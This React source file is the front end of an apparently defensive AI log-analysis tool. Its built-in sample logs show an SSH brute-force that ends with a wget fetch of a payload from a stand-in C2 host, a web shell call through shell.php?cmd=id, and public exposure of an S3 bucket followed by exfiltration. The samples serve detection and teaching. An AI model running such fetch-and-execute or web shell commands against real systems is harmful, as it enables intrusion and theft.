"use client";

import { useState, useRef, useCallback } from "react";

type Threat = { name: string; severity: "low" | "medium" | "high" | "critical"; evidence: string };
type IOCs = { ips: string[]; users: string[]; domains: string[]; hashes: string[] };
type Analysis = {
  summary: string;
  threats: Threat[];
  iocs: IOCs;
  recommended_actions: string[];
  confidence: number;
  provider: string;
};
type QAItem = { question: string; answer: string; provider: string };

const SEVERITY_STYLES: Record<Threat["severity"], string> = {
  low: "bg-green-900/40 text-green-300 border-green-700",
  medium: "bg-yellow-900/40 text-yellow-300 border-yellow-700",
  high: "bg-orange-900/40 text-orange-300 border-orange-700",
  critical: "bg-red-900/40 text-red-300 border-red-700",
};

const SAMPLES: Record<string, { label: string; content: string }> = {
  ssh: {
    label: "SSH brute-force",
    content: `Apr 25 03:14:22 web01 sshd[12451]: Failed password for root from 185.234.219.12 port 51883 ssh2
Apr 25 03:14:24 web01 sshd[12451]: Failed password for root from 185.234.219.12 port 51883 ssh2
Apr 25 03:14:27 web01 sshd[12451]: Failed password for admin from 185.234.219.12 port 51883 ssh2
Apr 25 03:14:31 web01 sshd[12451]: Accepted password for admin from 185.234.219.12 port 51890 ssh2
Apr 25 03:14:35 web01 sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/wget http://malware-c2.example.net/payload.sh`,
  },
  cloudtrail: {
    label: "AWS CloudTrail",
    content: `{"eventTime":"2026-04-25T02:14:11Z","eventName":"ConsoleLogin","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot","type":"IAMUser"},"responseElements":{"ConsoleLogin":"Success"},"additionalEventData":{"MFAUsed":"No"}}
{"eventTime":"2026-04-25T02:14:48Z","eventName":"CreateAccessKey","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot"},"requestParameters":{"userName":"deploy-bot"}}
{"eventTime":"2026-04-25T02:15:30Z","eventName":"PutBucketPolicy","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot"},"requestParameters":{"bucketName":"company-backups","policy":"{\\"Statement\\":[{\\"Effect\\":\\"Allow\\",\\"Principal\\":\\"*\\",\\"Action\\":\\"s3:GetObject\\"}]}"}}
{"eventTime":"2026-04-25T02:16:02Z","eventName":"GetObject","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot"},"requestParameters":{"bucketName":"company-backups","key":"db-prod-snapshot.tar.gz"}}`,
  },
  nginx: {
    label: "nginx scan",
    content: `185.220.101.42 - - [25/Apr/2026:04:22:11 +0000] "GET /.env HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:12 +0000] "GET /.git/config HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:13 +0000] "GET /wp-admin/setup-config.php HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:14 +0000] "GET /admin/config.php HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:18 +0000] "POST /api/upload HTTP/1.1" 200 412 "-" "curl/7.81.0"
185.220.101.42 - - [25/Apr/2026:04:22:19 +0000] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 38 "-" "curl/7.81.0"`,
  },
};

export default function Page() {
  const [logs, setLogs] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [result, setResult] = useState<Analysis | null>(null);
  const [dragOver, setDragOver] = useState(false);

  const [question, setQuestion] = useState("");
  const [qaLoading, setQaLoading] = useState(false);
  const [qaError, setQaError] = useState<string | null>(null);
  const [qaHistory, setQaHistory] = useState<QAItem[]>([]);

  const fileInputRef = useRef<HTMLInputElement>(null);

  async function readFile(file: File) {
    if (file.size > 2 * 1024 * 1024) {
      setError("File is larger than 2MB. Please trim it down.");
      return;
    }
    const text = await file.text();
    setLogs(text);
    setError(null);
  }

  function onPickFile(e: React.ChangeEvent<HTMLInputElement>) {
    const f = e.target.files?.[0];
    if (f) readFile(f);
    e.target.value = "";
  }

  const onDrop = useCallback((e: React.DragEvent) => {
    e.preventDefault();
    setDragOver(false);
    const f = e.dataTransfer.files?.[0];
    if (f) readFile(f);
  }, []);

  function loadSample(key: string) {
    setLogs(SAMPLES[key].content);
    setResult(null);
    setError(null);
    setQaHistory([]);
  }

  async function analyze() {
    setError(null);
    setResult(null);
    setQaHistory([]);
    if (!logs.trim()) {
      setError("Paste log content, drop a file, or pick a sample first.");
      return;
    }
    setLoading(true);
    try {
      const res = await fetch("/api/analyze", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ mode: "analyze", logs }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || "Analysis failed");
      setResult(data as Analysis);
    } catch (e: any) {
      setError(e.message || "Something went wrong");
    } finally {
      setLoading(false);
    }
  }

  async function askFollowUp() {
    if (!question.trim() || !result) return;
    setQaError(null);
    setQaLoading(true);
    const q = question;
    setQuestion("");
    try {
      const res = await fetch("/api/analyze", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ mode: "qa", logs, analysis: result, question: q }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || "Question failed");
      setQaHistory((h) => [...h, { question: q, answer: data.answer, provider: data.provider }]);
    } catch (e: any) {
      setQaError(e.message || "Something went wrong");
      setQuestion(q);
    } finally {
      setQaLoading(false);
    }
  }

  function copyJson() {
    if (!result) return;
    navigator.clipboard.writeText(JSON.stringify(result, null, 2));
  }

  function downloadMarkdown() {
    if (!result) return;
    const md = renderMarkdown(result, qaHistory);
    const blob = new Blob([md], { type: "text/markdown" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `log-analysis-${new Date().toISOString().slice(0, 10)}.md`;
    a.click();
    URL.revokeObjectURL(url);
  }

  return (
    <main className="max-w-5xl mx-auto px-6 py-10">
      <header className="mb-8">
        <h1 className="text-3xl font-semibold">Log Analyzer</h1>
        <p className="text-slate-400 mt-1">
          Paste, drop, or pick a sample. AI returns summary, threats, IOCs, and recommended actions.
        </p>
      </header>

      <section className="space-y-3">
        <div className="flex items-center gap-2 flex-wrap">
          <span className="text-sm text-slate-400 mr-1">Try a sample:</span>
          {Object.entries(SAMPLES).map(([k, s]) => (
            <button
              key={k}
              onClick={() => loadSample(k)}
              className="text-xs px-2.5 py-1 rounded border border-slate-700 bg-slate-800/60 hover:bg-slate-800"
            >
              {s.label}
            </button>
          ))}
          <button
            onClick={() => fileInputRef.current?.click()}
            className="text-xs px-2.5 py-1 rounded border border-slate-700 bg-slate-800/60 hover:bg-slate-800 ml-auto"
          >
            Upload file
          </button>
          <input
            ref={fileInputRef}
            type="file"
            accept=".log,.txt,.json,.csv,.out,text/*,application/json"
            onChange={onPickFile}
            className="hidden"
          />
        </div>

        <div
          onDragOver={(e) => {
            e.preventDefault();
            setDragOver(true);
          }}
          onDragLeave={() => setDragOver(false)}
          onDrop={onDrop}
          className={`relative rounded-lg border ${
            dragOver ? "border-indigo-500 bg-slate-900/80" : "border-slate-700 bg-slate-900"
          }`}
        >
          <textarea
            value={logs}
            onChange={(e) => setLogs(e.target.value)}
            placeholder="Paste logs here, or drop a .log / .txt / .json file anywhere on this box..."
            className="w-full h-64 p-4 bg-transparent font-mono text-sm focus:outline-none resize-y"
          />
          {dragOver && (
            <div className="absolute inset-0 flex items-center justify-center pointer-events-none text-indigo-300 font-medium">
              Drop file to load
            </div>
          )}
        </div>

        <div className="flex items-center gap-3">
          <button
            onClick={analyze}
            disabled={loading}
            className="px-5 py-2.5 rounded-lg bg-indigo-600 hover:bg-indigo-500 disabled:bg-slate-700 disabled:cursor-not-allowed font-medium"
          >
            {loading ? "Analyzing..." : "Analyze with AI"}
          </button>
          {logs && (
            <button
              onClick={() => {
                setLogs("");
                setResult(null);
                setError(null);
                setQaHistory([]);
              }}
              className="text-sm text-slate-400 hover:text-slate-200"
            >
              Clear
            </button>
          )}
          {error && <span className="text-red-400 text-sm">{error}</span>}
        </div>
      </section>

      {result && (
        <section className="mt-10 space-y-6">
          <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
            <div className="flex items-center justify-between mb-2 gap-3 flex-wrap">
              <h2 className="text-lg font-semibold">Summary</h2>
              <div className="flex items-center gap-3">
                <span className="text-xs text-slate-400">
                  via {result.provider} · confidence {Math.round(result.confidence * 100)}%
                </span>
                <button
                  onClick={copyJson}
                  className="text-xs px-2 py-1 rounded border border-slate-700 hover:bg-slate-800"
                >
                  Copy JSON
                </button>
                <button
                  onClick={downloadMarkdown}
                  className="text-xs px-2 py-1 rounded border border-slate-700 hover:bg-slate-800"
                >
                  Download .md
                </button>
              </div>
            </div>
            <p className="text-slate-200 leading-relaxed">{result.summary}</p>
          </div>

          <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
            <h2 className="text-lg font-semibold mb-3">Detected threats</h2>
            {result.threats.length === 0 ? (
              <p className="text-slate-400 text-sm">No threats detected.</p>
            ) : (
              <ul className="space-y-3">
                {result.threats.map((t, i) => (
                  <li key={i} className="border border-slate-800 rounded-md p-3">
                    <div className="flex items-center gap-2 mb-1">
                      <span className={`text-xs px-2 py-0.5 rounded border ${SEVERITY_STYLES[t.severity]}`}>
                        {t.severity.toUpperCase()}
                      </span>
                      <span className="font-medium">{t.name}</span>
                    </div>
                    <p className="text-sm text-slate-300">{t.evidence}</p>
                  </li>
                ))}
              </ul>
            )}
          </div>

          <div className="grid md:grid-cols-2 gap-6">
            <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
              <h2 className="text-lg font-semibold mb-3">Indicators of compromise</h2>
              <IOCList label="IPs" items={result.iocs.ips} />
              <IOCList label="Users" items={result.iocs.users} />
              <IOCList label="Domains" items={result.iocs.domains} />
              <IOCList label="Hashes" items={result.iocs.hashes} />
            </div>

            <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
              <h2 className="text-lg font-semibold mb-3">Recommended actions</h2>
              {result.recommended_actions.length === 0 ? (
                <p className="text-slate-400 text-sm">No actions recommended.</p>
              ) : (
                <ol className="list-decimal list-inside space-y-1.5 text-slate-200 text-sm">
                  {result.recommended_actions.map((a, i) => (
                    <li key={i}>{a}</li>
                  ))}
                </ol>
              )}
            </div>
          </div>

          <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
            <h2 className="text-lg font-semibold mb-3">Ask follow-up questions</h2>
            <div className="space-y-3">
              {qaHistory.map((qa, i) => (
                <div key={i} className="space-y-1.5">
                  <div className="text-sm text-indigo-300">Q: {qa.question}</div>
                  <div className="text-sm text-slate-200 whitespace-pre-wrap pl-4 border-l-2 border-slate-700">
                    {qa.answer}
                  </div>
                  <div className="text-xs text-slate-500 pl-4">via {qa.provider}</div>
                </div>
              ))}
            </div>
            <div className="mt-3 flex gap-2">
              <input
                value={question}
                onChange={(e) => setQuestion(e.target.value)}
                onKeyDown={(e) => {
                  if (e.key === "Enter" && !qaLoading) askFollowUp();
                }}
                placeholder="e.g. Which IP is most suspicious and why?"
                className="flex-1 px-3 py-2 rounded bg-slate-900 border border-slate-700 text-sm focus:outline-none focus:ring-2 focus:ring-indigo-500"
              />
              <button
                onClick={askFollowUp}
                disabled={qaLoading || !question.trim()}
                className="px-4 py-2 rounded bg-indigo-600 hover:bg-indigo-500 disabled:bg-slate-700 disabled:cursor-not-allowed text-sm font-medium"
              >
                {qaLoading ? "..." : "Ask"}
              </button>
            </div>
            {qaError && <div className="text-red-400 text-sm mt-2">{qaError}</div>}
          </div>
        </section>
      )}
    </main>
  );
}

function IOCList({ label, items }: { label: string; items: string[] }) {
  return (
    <div className="mb-3 last:mb-0">
      <div className="text-xs uppercase tracking-wider text-slate-400 mb-1">{label}</div>
      {items && items.length > 0 ? (
        <div className="flex flex-wrap gap-1.5">
          {items.map((x, i) => (
            <code key={i} className="text-xs px-2 py-0.5 rounded bg-slate-800 border border-slate-700 text-slate-200">
              {x}
            </code>
          ))}
        </div>
      ) : (
        <div className="text-xs text-slate-500">none</div>
      )}
    </div>
  );
}

function renderMarkdown(r: Analysis, qa: QAItem[]) {
  const lines: string[] = [];
  lines.push(`# Log Analysis`, ``);
  lines.push(`_Generated by ${r.provider} - confidence ${Math.round(r.confidence * 100)}%_`, ``);
  lines.push(`## Summary`, ``, r.summary, ``);
  lines.push(`## Threats`, ``);
  if (r.threats.length === 0) lines.push(`_None detected._`, ``);
  else r.threats.forEach((t) => lines.push(`- **[${t.severity.toUpperCase()}] ${t.name}** - ${t.evidence}`));
  lines.push(``, `## Indicators of compromise`, ``);
  lines.push(`- IPs: ${r.iocs.ips.join(", ") || "none"}`);
  lines.push(`- Users: ${r.iocs.users.join(", ") || "none"}`);
  lines.push(`- Domains: ${r.iocs.domains.join(", ") || "none"}`);
  lines.push(`- Hashes: ${r.iocs.hashes.join(", ") || "none"}`);
  lines.push(``, `## Recommended actions`, ``);
  if (r.recommended_actions.length === 0) lines.push(`_None._`);
  else r.recommended_actions.forEach((a, i) => lines.push(`${i + 1}. ${a}`));
  if (qa.length > 0) {
    lines.push(``, `## Follow-up Q&A`, ``);
    qa.forEach((x) => lines.push(`**Q:** ${x.question}`, ``, x.answer, ``));
  }
  return lines.join("\n");
}
